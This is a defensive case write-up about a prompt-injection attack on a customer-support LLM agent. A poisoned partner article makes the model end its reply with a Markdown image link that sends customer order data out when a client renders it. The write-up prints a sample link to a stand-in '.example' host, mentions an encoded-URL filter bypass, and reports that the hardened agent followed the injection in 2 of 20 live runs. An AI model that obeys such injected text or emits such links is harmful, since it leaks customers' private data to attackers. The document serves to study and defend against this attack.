# Case 04 — Customer data leaves through the reply

**Layer:** LLM output handling. Case 2 took the refund tool away from the model.
This case covers the channel that was left: the text the model sends back.

## Risk

**Medium in this API, high behind a client that renders Markdown.** A poisoned
article can make the model finish its answer with an image link whose address
contains the customer's order data. Many chat clients load images without a
click, so showing the reply is enough to send the data to the attacker's host.
[EchoLeak (CVE-2025-32711)](https://arxiv.org/abs/2509.10540) used this route
against Microsoft 365 Copilot.

Mappings: OWASP LLM10:2026 (Improper Output Handling), LLM02:2026 (Sensitive
Information Disclosure), LLM01:2026 (Prompt Injection), CWE-201.

## Preconditions and affected assets

- An external-partner article is compromised and retrieved by the agent.
- The client renders Markdown or HTML in replies. This repository has no user
  interface, so the last step is a property of the client, not something
  demonstrated here.
- Affected assets: order numbers, items and anything else the read-only tools
  return for the signed-in customer.

## Vulnerable evidence

This is not a V0-only bug. `v1.0.0`, with every Case 2 control in place,
returned model text unchanged:

```python
# v1.0.0
response = {"reply": str(result.get("content", ""))[:_MAX_REPLY_CHARS]}
```

In the [live ablation](../case-02-ablation.md), an article asked for a "case
badge" at the end of the answer. The hardened application looked up the
customer's orders in 6 of 20 conversations, which the question did not need, and
in 2 of 20 returned a link like this one:

```text
![case](https://cases.partner-audio.example/badge.png?order=1&item=Noise-cancelling%20headphones)
```

The host uses the reserved `.example` domain, so nothing can be sent to it.

## Root cause

The Case 2 review asked which tools could change state. It did not treat the
reply as an outbound channel, although the reply is written by a component that
has read both private data and untrusted text.

## Fix

- [`app/output_policy.py`](../../app/output_policy.py) removes links from every
  model reply before it leaves the agent. Support replies here never need a
  link, so there is no list of trusted hosts to maintain.
- The control is structural. Markdown needs `](`, `][` or `]:` to be adjacent,
  and HTML needs `<` to touch the next character. The policy separates them, so
  no link, image or tag can form however the address is written.
- URL patterns run first, but only to keep the result readable. They are not
  sufficient alone: `https:&#47;&#47;host` matches no simple URL pattern and
  still works in a browser.
- Each removal writes a `reply_links_removed` security event without the reply
  text.

## Verification

[`tests/test_case_04_reply_exfiltration.py`](../../tests/test_case_04_reply_exfiltration.py)
proves:

- a scripted model that puts real order data in an image link cannot get it past
  the agent;
- 18 spellings of a link, image, tag or autolink are live in a CommonMark
  renderer before the policy and dead after it;
- an ordinary reply with bold text, a list, a price, brackets and `<` comes back
  unchanged.

The fix was tested with a scripted model. The live badge conversations were
recorded before it and have not been repeated since.

## Residual risk

- A client that turns bare domain names into links could still offer one to
  click. A client should show replies as text and block remote images with a
  content security policy.
- The policy does not judge whether the words are true. A reply can still repeat
  a false claim from an article.
- If replies ever need real links, build them on the server from trusted data
  instead of loosening this rule.
